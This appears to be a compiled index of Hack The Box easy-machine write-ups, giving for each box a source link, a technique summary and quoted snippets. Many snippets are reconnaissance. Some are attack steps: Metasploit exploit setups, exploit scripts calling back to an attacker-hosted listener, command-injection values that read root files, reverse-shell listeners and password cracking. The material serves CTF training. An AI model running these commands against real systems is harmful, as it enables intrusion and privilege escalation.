  - `**>>>**[**https://gtfobins.github.io/gtfobins/perl/#sudo**](https://gtfobins.github.io/gtfobins/perl/#sudo)`
  - `Shocker, while fairly simple overall, demonstrates the severity of the renowned Shellshock exploit, which affected millions of public-facing servers.`
  - `**nmap -sV -sC -p- -vvv <TARGETIP> -oA ./ShockerNmapOuput -T4**`
  - `To check whether the target system is vulnerable to ShellShock or not, we use this Nmap script.`
  - `ShellShock Nmap Script`
  - `**nmap <TARGETIP> -p 80 --script=http-shellshock --script-args uri=/cgi-bin/user.sh -T4 -vvv**`
  - `ShellShock Nmap Results`
  - `We are sure that **shellshock vulnerability exists** on this machine from the Nmap outputs at the moment.`

## Hack The Box Keeper Writeup
- Source : `achines/easy/README.md` — https://medium.com/@li_allouche/hack-the-box-keeper-writeup-56644dc6a55f
- Techniques indexées : Request Tracker default creds, find user's KeePass info in notes, exploit CVE-2023-32784 KeePass memory dump for master password, extract SSH key
  - `Proceeding with a comprehensive network reconnaissance facilitated by Nmap, I uncovered the presence of two accessible ports:`
  - `* SSH port: 22`
  - `ssh lnorgaard@<IP>`
  - `python3 -m http.server`
  - `wget http://<IP>:8000/RT30000.zip`
  - `## 5- KeePass Exploit (CVE-2023–32784)`
  - `### SSH for Privilege Escalation:`
  - `ssh root@<IP> -i id_rsa`

## Hack The Box — Devel Walkthrough/Writeup OSCP
- Source : `achines/easy/README.md` — https://medium.com/@fularam.prajapati/hack-the-box-devel-walkthrough-writeup-oscp-68b3a0238515
- Techniques indexées : Upload ASPX webshell via anonymous FTP to IIS webroot, kernel exploit for SYSTEM
  - `msf exploit(handler) > set payload windows/meterpreter/reverse_tcp`
  - `I Used 3rd exploit from this and joint my background session to this exploit as show in below POC.`
  - `After running this exploit msf give us the list of exploit which can be use for local exploitation.`
  - `As always we will be running nmap scan.`
  - `nmap -sC -sT -sV -O <IP>`
  - `After running nmap script we can see that our attack vector will be FTP[80] and Http[80], after doing some google/searchsploit we didn’t find any vulnerable services.`
  - `From our nmap script we found that we can login into ftp using anonymous username and password and we get in by this.`
  - `Now the next step will be create exploit for shell.`

## Hack The Box — Jerry Write-up
- Source : `achines/easy/README.md` — https://medium.com/ctf-writeups/hack-the-box-jerry-write-up-6f045601315f
- Techniques indexées : Login to Tomcat manager with default credentials, deploy WAR file reverse shell for SYSTEM
  - `We then configure our exploit with the login credentials, the host, the payload, and the target. Once that is all set up all we need to do type is `exploit` , fingers-crossed!`
  - `File upload? I smell an exploit…`
  - `After chucking some random words together, we come across an exploit that makes use of authenticated upload, so the next step is to load up `msfconsole``
  - `nmap -sV <IP>`
  - `Looking for some RCE`
  - `We set our exploit by typing in `use multi/http/tomcat_mgr_upload` .`

## HackTheBox - Broker
- Source : `achines/easy/README.md` — https://medium.com/@johnniketas/hackthebox-broker-4dd1bcbf3daa
- Techniques indexées : Exploit Apache ActiveMQ CVE-2023-46604 for shell, sudo nginx config to write root SSH key
  - `git clone https://github.com/evkl1d/CVE-2023-46604`
  - `python exploit.py -i <target-ip> -p <target-port> -u <url-to-poc.xml>`
  - `python exploit.py -i <IP> -p 61616 -u http://<IP>:80/poc.xml`
  - `Running ‘sudo -l’ shows that the activemq user can run ‘nginx’ with sudo privileges without a <REDACTED> enter or click to view image in full size`
  - `nmap -sC -sV -oA <IP>`
  - `Nmap’s output here’s shows TCP port 80 is open, so that’s the first place I’ll look. Before being allowed access to the website, I’m required to authenticate:`
  - `nmap -p- <IP>`
  - `Now I just need figure out how to actually exploit this vulnerability so I’ll continue my search on Google, which led to me to this GitHub repository:`

## HackTheBox - CozyHosting
- Source : `achines/easy/README.md` — https://medium.com/@johnniketas/hackthebox-cozyhosting-c6e5272e7090
- Techniques indexées : Leak session cookie from Spring Boot Actuator endpoints, command injection in SSH hostname field, crack PostgreSQL hash, sudo ssh for root
  - `Hashcat can’t crack the kanderson’s hash, but it outputs a plaintext password of ‘manchesterunited’ for the admin hash:`
  - `sudo nmap -sC -sV -oA scan <IP>`
  - `With RCE, I can simply pass it a Bash reverse shell, which I will base64 encode to remove any complications with special characters:`
  - `With the outputted base64 string, I’ll echo it, pipe it to base64 decode, and pipe that to bash. Here is what my full ‘username’ parameter will look like:`
  - `First I’ll run sudo -l to see what binaries Josh can run with Sudo, if any:`
  - `sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x`
  - `With just two open ports on the box, SSH and HTTP, I’ll look at the web server being hosted on the box after adding the domain, cozyhosting.htb, to my /etc/hosts file.`
  - `I’ll run GoBuster and FuFF against the web server for directory and subdomain enumeration:`

## HackTheBox [21] : Busqueda-Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hackthebox-21-busqueda-writeup-dd4cf53b2d58
- Techniques indexées : Exploit eval() code injection in Searchor Python library, find creds in .git config, relative PATH sudo abuse for root
  - `"com.docker.compose.oneoff":"False","com.docker.compose.project":"docker","com.docker.compose.project.config_files":"docker-compose.yml",`
  - `> **>>>**[**https://docs.docker.com/reference/cli/docker/inspect/**](https://docs.docker.com/reference/cli/docker/inspect/)`
  - `"com.docker.compose.project.working_dir":"/root/scripts/docker","com.docker.compose.service":"db","com.docker.compose.version":"1.29.2"}}' | jq .**`
  - `## Exploiting Python command injection for user access and escalating to root via Git credentials and a system script.`
  - `**sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-ps**`
  - `**sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect '{{json .Config}}' 960873171e2e**`
  - `sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect ‘{{json .Config}}’ 960873171e2e`
  - `**sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect '{{json .Config}}' f84a6b33fb5a**`

## HackTheBox [24] : Sau-Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hackthebox-24-sau-writeup-724b3dff4ac9
- Techniques indexées : Exploit request-baskets SSRF (CVE-2023-27163) to access internal Maltrail, OS command injection (CVE-2023-27163) for shell, sudo systemctl for root
  - `## Request-Baskets SSRF, The Maltrail Vulnerability & Sudo Misconfiguration`
  - `> **>>>**[**https://github.com/spookier/Maltrail-v0.53-Exploit**](https://github.com/spookier/Maltrail-v0.53-Exploit)`
  - `**python3 exploit.py [listening_IP] [listening_PORT] [target_URL]**`
  - `Before running the exploit let’s start the nc listener.`
  - `**python3 exploit.py <HTBoxVPNIP> 1337 http://<TargetIP>:55555/yaumov**`
  - `**nmap -sVC -p- -T4 -vvv <TargetIP> -oA SAUNmapfullportscan**`
  - `**nmap --script vuln -p 22,80,8338,55555 -T4 -vvv -oA SauVulnScan <TargetIP>**`
  - `nmap — script vuln -p 22,80,8338,55555 -T4 -vvv -oA SauVulnScan <TargetIP>`

## HackTheBox Timelapse Writeup
- Source : `achines/easy/README.md` — https://medium.com/@StitchedCubez/hackthebox-timelapse-writeup-b9cf3c14977
- Techniques indexées : Crack PFX from SMB share, extract cert/key for WinRM, read LAPS password from AD for Administrator
  - `john --wordlist=/usr/share/wordlists/rockyou.txt john.txt`
  - `john --wordlist=/usr/share/wordlists/rockyou.txt john.key`
  - `When running an **nmap** scan on Windows machines, it usually returns a bunch of open ports and requires prioritizing which ports are most interesting to enumerate.`
  - `zip2john winrm_backup.zip > john.txt`
  - `pfx2john legacyy_dev_auth.pfx > john.key`
  - `openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes`
  - `openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem`

## HackTheBox Writeup — Doctor
- Source : `achines/easy/README.md` — https://jdroberts96.medium.com/hackthebox-writeup-doctor-a07a5405b0f9
- Techniques indexées : Server-Side Template Injection in Flask app for command execution, Splunk Universal Forwarder RCE for root
  - `As always we start with a nmap to find open ports and services.`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)`
  - `* Which field is SSTI present?`
  - `5. Confirming SSTI Execution`
  - `7. Foothold via SSTI`

## HackTheBox Writeup — Editorial
- Source : `achines/easy/README.md` — https://medium.com/@firstprof.com/hackthebox-writeup-editorial-46df30be745f
- Techniques indexées : Exploit SSRF in cover upload to access internal API, find credentials in Git repository history, CVE-2022-24439 GitPython RCE with sudo for root
  - `22/tcp open ssh Open SSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)`
  - `_a list of APIs with the different paths so we add them to the SSRF payload in localhost the request :_`
  - `dev@editorial:~/apps/.git$ git log`
  - `dev@editorial:~/apps/.git$ git show 1e84a036b2f33c59e2390730699a488c65643d28`
  - `sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c touch% /tmp/pwned'`
  - `sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c "cat% /root/root.txt% >% /tmp/root.txt"'`
  - `_nmap revels three opened ports, Port 22 serving SSH and Port 80 serving HTTP with a domain name of editorial.htb ._`
  - `_we can see a website for books and there is upload function in it._`

## HackTheBox — Cap (Writeup)
- Source : `achines/easy/README.md` — https://medium.com/@ruruuu/hackthebox-cap-writeup-95e2d8ca64c2
- Techniques indexées : IDOR vulnerability exposes PCAP with FTP creds, Python has cap_setuid capability for root
  - `> For information, gunicorn is a Python WSGI HTTP server.`
  - `Gobuster scan`
  - `Command injection trial`
  - `We’re taken directly to Nathan’s home directory, giving us access to the user flag. Let’s see if he reuses his credentials for his SSH account:`
  - `SSH user access`
  - `Luckily, we’ll immediately find the privilege elevation vector with linpeas. Python has the `setuid` capability which will allow us to become root:`
  - `* **Credentials reuse**: nathan has the same password for FTP as for SSH.`
  - `* **Misconfigured capability**: the python capability has the right to change its UID, which makes it possible to become root.`

## HackTheBox — GoodGames
- Source : `achines/easy/README.md` — https://arz101.medium.com/hackthebox-goodgames-20358b06420c
- Techniques indexées : SQL injection in login to dump admin hash, SSTI in Flask dashboard for shell in container, mount host filesystem for root
  - `We can’t perform sqli like this as it’s matching the format of an email address so , I intercepted the request with burp and save the request , after that ran `sqlmap``
  - `We can then just skip the rest of the data as we only needed the admin hash, using crackstation to crack hash we can get the password `superadministrator``
  - `So here I thought of adding an ssh for `augustus` by creating a `.ssh` folder and adding the public key in `authorized_keys` file`
  - `But the host machine didn’t had ssh service running when we ran nmap , could be that it’s open locally or we can access it from the container`
  - `Running `sudo -l` to see what permissions we have but there's no sudo binary`
  - `80/tcp open ssl/http Werkzeug/2.0.2 Python/3.9.2`
  - `sqlmap -r sql --batch -D main -T user --dump`
  - `So now let’s look for an input field where we can test for SSTI payloads`

## HackTheBox — Netmon [Writeup]
- Source : `achines/easy/README.md` — https://medium.com/@vladtoie/hackthebox-netmon-writeup-32f69d755468
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM
  - `# Nmap 7.70 scan initiated Wed Jul 10 22:58:39 2019 as: nmap -A -p 21,80,135,139,445,5985,47001 -oN nmap.txt <IP>`
  - `Nmap scan report for <IP>`
  - `445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds`
  - `Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windowsHost script results:`
  - `After that, I used the following combination of **strings + grep** in order to filter all the gibberish:`
  - `strings PRTG\ Configuration.old.bak | grep -C 3 dbpassword`

## HackTheBox — Planning (Writeup)
- Source : `achines/easy/README.md` — https://medium.com/@ruruuu/hackthebox-planning-writeup-3a1d6d597cca
- Techniques indexées : Subdomain fuzzing reveals vulnerable Grafana instance, exploit CVE-2024-9264 for RCE, enumerate cron job for root
  - `I then uploaded the shell to the machine via Python’s http.server module and found RCE :`
  - `Looking at the open ports on the server, I found port 8000, which I redirected to my machine using SSH port forwarding `ssh -L 8000:127.0.0.1:8000 enzo@planning.htb` :`
  - `The fact that the user is root already tipped me off that the service is running in a Docker environment.`
  - `With a bit of luck, I thought that Enzo would reuse his credentials on the SSH service, which was the case. This brings us to the user flag :`

## HackTheBox — “Blunder”
- Source : `achines/easy/README.md` — https://medium.com/@paradoxis/hackthebox-blunder-d3669b73875c
- Techniques indexées : Generate wordlist from site via CeWL, bypass Bludit brute-force protection, upload PHP shell, CVE-2019-14287 sudo bypass for root
  - `Running the nmap scan reveals one open port`
  - `While I initially thought this would be enough to get in, it appeared that the metasploit module requires an authenticated session to perform the exploit.`
  - `Using all previous information, I fired up metasploit, chose the right exploit and fired it against the target.`
  - `Finding the SHA1 hash + salt`

## HackTheBox: Bastion Walkthrough
- Source : `achines/easy/README.md` — https://dorian5.medium.com/hackthebox-bastion-walkthrough-92de60dee297
- Techniques indexées : Access SMB backup share, mount VHD file, dump SAM hashes, crack mRemoteNG config for admin
  - `Our nmap scans reveal a number of Windows-related ports open, but minimal detail.`
  - `I moved the SAM and SYSTEM files to my Kali box in order to attempt to crack the password hashes. First we use samdump2 to create a file for hashcat.`
  - `Using our creds, we can ssh to the box as administrator…`

## Headless
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=FDCpJbS1OuQ
- Techniques indexées : Steal admin cookie via blind XSS in User-Agent header, access dashboard, command injection for shell, syscheck sudo script for root

## HTB Writeup: Headless
- Source : `achines/easy/README.md` — https://medium.com/@ankitsinha81195_47457/htb-writeup-headless-67fd05b685b5
- Techniques indexées : Steal admin cookie via blind XSS in User-Agent header, access dashboard, command injection for shell, syscheck sudo script for root
  - `Let’s fire up the XSS query in user agent field and comment field to dig the cookie being created and start our Python server to see if anything is reflected or not:`
  - `Firing XSS query to obtain cookie`
  - `Replacing the obtained cookie to get the admin dashboard`
  - `**nmap -Pn -sS -sV -sC -T4 <IP>**`
  - `· 22 running SSH`
  - `**Lets run nikto to find out more:**`
  - `**nikto -h <IP>:5000**`
  - `We can see that cookie is created without HTTPonly flag.`

## HTB Writeup: “Active” — GPP Password + Kerberoasting = DA Access
- Source : `achines/easy/README.md` — https://medium.com/@akeelwani084/htb-writeup-active-gpp-password-kerberoasting-da-access-7059445748bf
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN
  - `We crack the hash using `hashcat`:`
  - `## 🔍 Step 1: Initial Enumeration with Nmap`
  - `We begin with a standard Nmap scan to identify open ports:`
  - `nmap -sV <IP>`
  - `We look at available shares using `smbclient`:`
  - `smbclient -L \\\\<IP>\\`
  - `smbclient //<IP>/Replication`
  - `With a valid domain user, we can attempt a Kerberoasting attack using Impacket:`

## HTB —Knife
- Source : `achines/easy/README.md` — https://joshuanatan.medium.com/htb-knife-7cf987fa7cac
- Techniques indexées : Exploit PHP backdoor via User-Agentt header for RCE, sudo knife exec Ruby for root
  - `4. **sudo -l**(to know any sudo commands available for james) -->`
  - `After executing the exploit, see the second terminal, we can interact with the system, similar to the previous one. Then, we can execute our exploit.`
  - `2. Exploit php 8.1.0-dev to get backdoor and reverse shell`
  - `3. Exploit knife to issue OS command as root`
  - `nmap -A -v 10.10.10.242Legends:`
  - `Nmap scan result`
  - `back to the Nmap scan result`
  - `curl -X OPTIONS http://<IP> -i`

## HTB: Permx Writeup / Walkthrough
- Source : `achines/easy/README.md` — https://medium.com/@pk2212/htb-permx-writeup-walkthrough-df745737713b
- Techniques indexées : Exploit Chamilo CVE-2023-4220 unrestricted file upload for RCE, symlink /etc/sudoers via ACL script to add sudo ALL for root
  - `I started with a classic nmap scan, but the result was not interesting because only ssh port 22 and http port 80 were open.`
  - `Because I couldn’t find any functions there that I could test for vulnerabilities, I used ffuf to search for subdomains.`
  - `I immediately searched online for vulnerabilities of Chamilo and found CVE-2023-4220 and a GitHub repository through which I could execute remote commands.`
  - `To get a reverse shell, I used the “Python3 shortest” from [revshells.com](https://www.revshells.com/). Don’t forget to adjust your attacker-ip and listening port.`
  - `With this password I logged in as the user mtz via ssh.`
  - `With sudo I was able to execute the file /opt/acl.sh.`
  - `Then I executed acl.sh with sudo, specifying “read write” as the permission and the symbolic link as the target file.`

## Irked
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-irked-walkthrough/
- Techniques indexées : Exploit UnrealIRCd <IP> backdoor for shell, extract password from steganography image for root
  - `msf5 exploit(unix/irc/unreal_ircd_3281_backdoor) > exploit`
  - `Let’s start off with our basic Nmap command to find out the open ports and services.`
  - `nmap -p- -sV <IP> --open`
  - `As you can see that port 22,80 is open for ssh, http services respectively, some other ports for IRC (unrealircd) are available.`
  - `use exploit/unix/irc/unreal_ircd_3281_backdoor`
  - `msf5 exploit(unix/irc/unreal_ircd_3281_backdoor) > set rhosts <IP>`
  - `msf5 exploit(unix/irc/unreal_ircd_3281_backdoor) > set lhost <IP>`
  - `msf5 exploit(unix/irc/unreal_ircd_3281_backdoor) > set rport 6697`

## Irked
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/irked/
- Techniques indexées : Exploit UnrealIRCd <IP> backdoor for shell, extract password from steganography image for root
  - `As always we will start with nmap to scan for open ports and services :`
  - `nmap -sV -sT -sC irked.htb`
  - `There is ssh running on port 22 and http running on port 80. Let’s take a look at http.`
  - `That if there is an irc server running on the machine, then probably it will be in the port range from 6000 to 7000. So I ran another nmap scan :`
  - `nmap -p 6000-7000 -sV -sT -sC irked.htb`
  - `wget http://irked.htb/irked.jpg`
  - `as root. So we can simply get a reverse shell by putting the payload in`
  - `, Then after running the binary again it should execute the payload.`

## Irked
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-irked/
- Techniques indexées : Exploit UnrealIRCd <IP> backdoor for shell, extract password from steganography image for root
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-17 14:02 EST`
  - `to obtain the SSH credentials for the low privileged user then got root by exploiting a vulnerable SUID binary.`
  - `UnrealIRCd MSF exploit for initial foothold`
  - `# nmap -p- -sC -sV <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)`
  - `The box is running UnrealIRCd and searchsploit shows there’s an MSF exploit for it:`
  - `msf5 exploit(unix/irc/unreal_ircd_3281_backdoor) > show options`

## Irked
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/irked-writeup-w-o-metasploit
- Techniques indexées : Exploit UnrealIRCd <IP> backdoor for shell, extract password from steganography image for root
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `Nope. Next, we run gobuster to enumerate directories.`
  - `Let’s see if there are any nmap scripts that check for this vulnerability.`
  - `tells us that not only can nmap detect it, but it can also be used to start a netcat listener that would give us a shell on the system.`

## Irked
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=OGFTM_qvtVI
- Techniques indexées : Exploit UnrealIRCd <IP> backdoor for shell, extract password from steganography image for root

## Jerry
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-jerry-walkthrough/
- Techniques indexées : Login to Tomcat manager with default credentials, deploy WAR file reverse shell for SYSTEM
  - `msf exploit(multi/http/tomcat_mgr_upload) > exploit`
  - `nmap -sV <IP>`
  - `So here, we notice very interesting result from nmap scan, it shows`
  - `tomcat_mgr_upload exploit`
  - `msf> use exploit/multi/http/tomcat_mgr_upload`
  - `msf exploit(multi/http/tomcat_mgr_upload) > set rhost <IP>`
  - `msf exploit(multi/http/tomcat_mgr_upload) > set rport 8080`
  - `msf exploit(multi/http/tomcat_mgr_upload) > set HttpUsername tomcat`

## Jerry
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/jerry/
- Techniques indexées : Login to Tomcat manager with default credentials, deploy WAR file reverse shell for SYSTEM
  - `Then we will upload our payload to the server.`
  - `Starting with nmap to scan for tcp ports and services :`
  - `nmap -sV -sT <IP>`
  - `To get a reverse shell we will use msfvenom to create the payload :`
  - `nc -lvnp 4449`

## Jerry
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=PJeBIey8gc4
- Techniques indexées : Login to Tomcat manager with default credentials, deploy WAR file reverse shell for SYSTEM

## Jerry
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/jerry-writeup-w-o-metasploit
- Techniques indexées : Login to Tomcat manager with default credentials, deploy WAR file reverse shell for SYSTEM
  - `Port 8080 is running Apache Tomcat and the nmap scan found the`
  - `page, which is the login page to the Manager interface. The nikto scan identified that this page is using the default credentials`
  - `Upload the file on the Tomcat Application Manager and deploy it.`

## Just a moment...
- Source : `achines/easy/README.md` — https://thecybersecguru.com/ctf-walkthroughs/mastering-facts-beginners-guide-from-hackthebox/
- Techniques indexées : Register low-priv user, exploit IDOR in profile update to grant admin role, path traversal to read SSH key, sudo `facter --custom-dir` Ruby execution for root

## Just a moment...
- Source : `achines/easy/README.md` — https://thecybersecguru.com/ctf-walkthroughs/mastering-eloquia-beginners-guide-from-hackthebox/
- Techniques indexées : Microservice (Eureka discovery) OAuth callback lacks state parameter, CSRF the admin into linking attacker's Qooqle account to admin Eloquia profile for admin login

## Keeper
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=0AafRQIaWmQ
- Techniques indexées : Request Tracker default creds, find user's KeePass info in notes, exploit CVE-2023-32784 KeePass memory dump for master password, extract SSH key

## Keeper
- Source : `achines/easy/README.md` — https://erichogue.ca/2024/02/HTB/Keeper
- Techniques indexées : Request Tracker default creds, find user's KeePass info in notes, exploit CVE-2023-32784 KeePass memory dump for master password, extract SSH key
  - `/usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz`
  - `Nmap? More like slowmap.🐢`
  - `"nmap -vvv -p "`
  - `~] Starting Nmap 7.94`
  - `Nmap scan report`
  - `22/tcp open ssh syn-ack OpenSSH 8.9p1 Ubuntu 3ubuntu0.3`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Knife
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=93JnRTF5sQM
- Techniques indexées : Exploit PHP backdoor via User-Agentt header for RCE, sudo knife exec Ruby for root

## Knife
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/knife-hackthebox-walkthrough/
- Techniques indexées : Exploit PHP backdoor via User-Agentt header for RCE, sudo knife exec Ruby for root
  - `RCE (Python)`
  - `As per the Nmap result, two ports are opened i.e. port 80 -HTTP and port 22 –SSH.`
  - `On exploit db, we get the exploit EBD –ID 49933 download the script from the below link and save it.`
  - `Run the Nmap to know the open ports and services.`
  - `nmap –A <IP>`
  - `nikto –h <IP>`
  - `Let’s Google the PHP8.1 exploit.`
  - `nc –lvp 2334`

## Kobold
- Source : `achines/easy/README.md` — https://www.hassanhamadi.me/writeups/htb-kobold
- Techniques indexées : Send unauth POST to `/api/mcp/connect` injecting busybox reverse shell into child_process.spawn(), `newgrp docker` for container escape with bind-mounted host root
  - `PrivateBin LFI to RCE (CVE-2025-64714)`
  - `Sudo CVE-2025-32463 fails without the sudo password`
  - `Foothold - MCPJam RCE (CVE-2026-23744)`
  - `The exploit sends a payload that instructs MCPJam to install a new MCP server configured to execute a reverse shell via busybox:`
  - `This fails because the exploit requires the sudo password, which we don’t have. That’s what I get for blind firing without reading the requirements first.`
  - `RCE achieved inside the Docker container as`
  - `# uid=1001(ben) gid=111(docker) groups=111(docker),37(operator),1001(ben)`
  - `Nmap reveals SSH on port 22, nginx on ports 80/443, and an unknown service on port 3552. Wildcard SSL cert hints at subdomains`

## Kobold
- Source : `achines/easy/README.md` — https://hackwithhusnain.com/kobold-htb-machine-walkthrough/
- Techniques indexées : Send unauth POST to `/api/mcp/connect` injecting busybox reverse shell into child_process.spawn(), `newgrp docker` for container escape with bind-mounted host root
  - `print(f"{CYAN}║ 🔥 MCPJam Inspector RCE Exploit (CVE-2026-23744) ║{RESET}")`
  - `The exploit works like this: the payload POSTs a`
  - `"args": ["-c", f"curl http://{lhost}:80/rce-ok"],`
  - `print(f"{YELLOW}[*] Sending final RCE payload...{RESET}")`
  - `Starting with an nmap scan, as always, to enumerate open ports and services. Among the results,`
  - `Subdomain enumeration is the next step. Gobuster in`
  - `gobuster vhost -u https://kobold.htb -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt --append-domain --no-tls-validation`
  - `Without sanitization or authentication, an attacker can supply an arbitrary shell command – in this case, a base64-encoded reverse shell.`

## Kobold
- Source : `achines/easy/README.md` — https://securitywalay.com/blogs/kobold-htb-writeup/
- Techniques indexées : Send unauth POST to `/api/mcp/connect` injecting busybox reverse shell into child_process.spawn(), `newgrp docker` for container escape with bind-mounted host root
  - `The attack chain bypasses initial misdirections (PrivateBin operator group writes, MCPJam RCE) to exploit a subtle but critical flaw: user`
  - `"args": ["-c", f"curl http://{lhost}/rce-ok"],`
  - `Command: nmap -Pn -sV -A -sS <IP> -o nmap Command:…`
  - `Docker group misconfiguration`
  - `Docker containers`
  - `implicit Docker group access`
  - `newgrp docker`
  - `grants full Docker daemon control, enabling`

## Lame
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-lame-walkthrough/
  - `msf exploit(multi/samba/usermap_script) > exploit`
  - `so let’s begin with nmap port enumeration.`
  - `nmap -sV <IP>`
  - `From nmap result we saw`
  - `is running in victim’s machine therefore next I search for any exploit related to this service in Google.`
  - `link of exploit DB.`
  - `use exploit/multi/samba/usermap_script`
  - `msf exploit(multi/samba/usermap_script) > set rhost <IP>`

## Lame
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/lame-writeup-w-o-metasploit
  - `Run the exploit on the attack machine. As mentioned in the instructions, the exploit takes the PID of the udevd netlink socket as an argument.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `After a quick google search, nothing major pops up. Nmap contains multiple scripts that can brute force credentials amongst other things.`

## Lame — Hack The Box — Walkthrough
- Source : `achines/easy/README.md` — https://medium.com/@coopertimewell/lame-hack-the-box-walkthrough-c6493220bbe0
  - `As always, let’s start with our nmap scan.`
  - `Easiest way to move forward here is to set your options within Metasploit’s `msfconsole` and run the exploit script.`

## Late
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=SU1-LPCkjCw
- Techniques indexées : Upload image with SSTI payload to Flask-based OCR app, exploit Jinja2 SSTI for shell, write to SUID append script for root

## Legacy
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-legacy-walkthrough/
  - `msf exploit(windows/smb/ms08_067_netapi) >exploit`
  - `so let’s begin with nmap port enumeration.`
  - `nmap -A <IP>`
  - `When I extract the complete result of nmap I found the following details`
  - `As we know in Windows XP Port 445 was vulnerable to netapi exploit and it was a remarkable vulnerability in SMB protocol.`
  - `Let confirm SMB vulnerability in victims system using nmap script.`
  - `nmap --script vuln -p445 <IP>`
  - `use exploit/windows/smb/ms08_067_netapi`

## Legacy
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/legacy-writeup-w-o-metasploit
  - `that explains how to exploit the Eternal Blue vulnerability without using Metasploit. We’ll use it to run the exploit on the target machine.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `SMB has had its fair share of vulnerabilities in the past, so let’s first run nmap scripts to determine if it is vulnerable.`

## LinkVortex
- Source : `achines/easy/README.md` — https://www.hackthebox.com/machines/linkvortex
- Techniques indexées : Dump exposed .git directory for credentials, exploit Ghost CMS symlink vulnerability for file read and privilege escalation
  - `Ready. Set. PWN!`

## Love
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/love-hackthebox-walkthrough/
- Techniques indexées : SSRF via file scanner reads internal admin page with creds, exploit Voting System upload, AlwaysInstallElevated for SYSTEM
  - `Unrestricted file upload to RCE`
  - `We discovered an upload feature for uploading profile photographs while updating the admin profile. We’ll attempt to upload a PHP backdoor here.`
  - `Let’s begin with a Nmap version scan to discover open and running services and their versions.`
  - `nmap –sV <IP>`
  - `Testing SSRF`
  - `Returning to the File Scanner web page, we’ll attempt to test SSRF by scanning the following URL.`
  - `Server Side Request Forgery (SSRF)`
  - `You may upload simple-backdoor.php by browsing to the directory /usr/share/webshell/php.`

## Love
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=V_7ubkfnPK4
- Techniques indexées : SSRF via file scanner reads internal admin page with creds, exploit Voting System upload, AlwaysInstallElevated for SYSTEM

## Love Writeup (HackTheBox)
- Source : `achines/easy/README.md` — https://doomdesire.medium.com/love-writeup-hackthebox-f5a32aec9b56
- Techniques indexées : SSRF via file scanner reads internal admin page with creds, exploit Voting System upload, AlwaysInstallElevated for SYSTEM
  - `* [https://blog.sqreen.com/ssrf-explained/](https://blog.sqreen.com/ssrf-explained/): SSRF Explained`
  - `We can start with the standard nmap, scanning all ports:`
  - `nmap -sC -sV -p- <IP> -oA Love`
  - `Starting Nmap 7.91 ( https:`
  - `Nmap scan report for <IP>`
  - `80/tcp open http Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1 j PHP/7.3.27)`
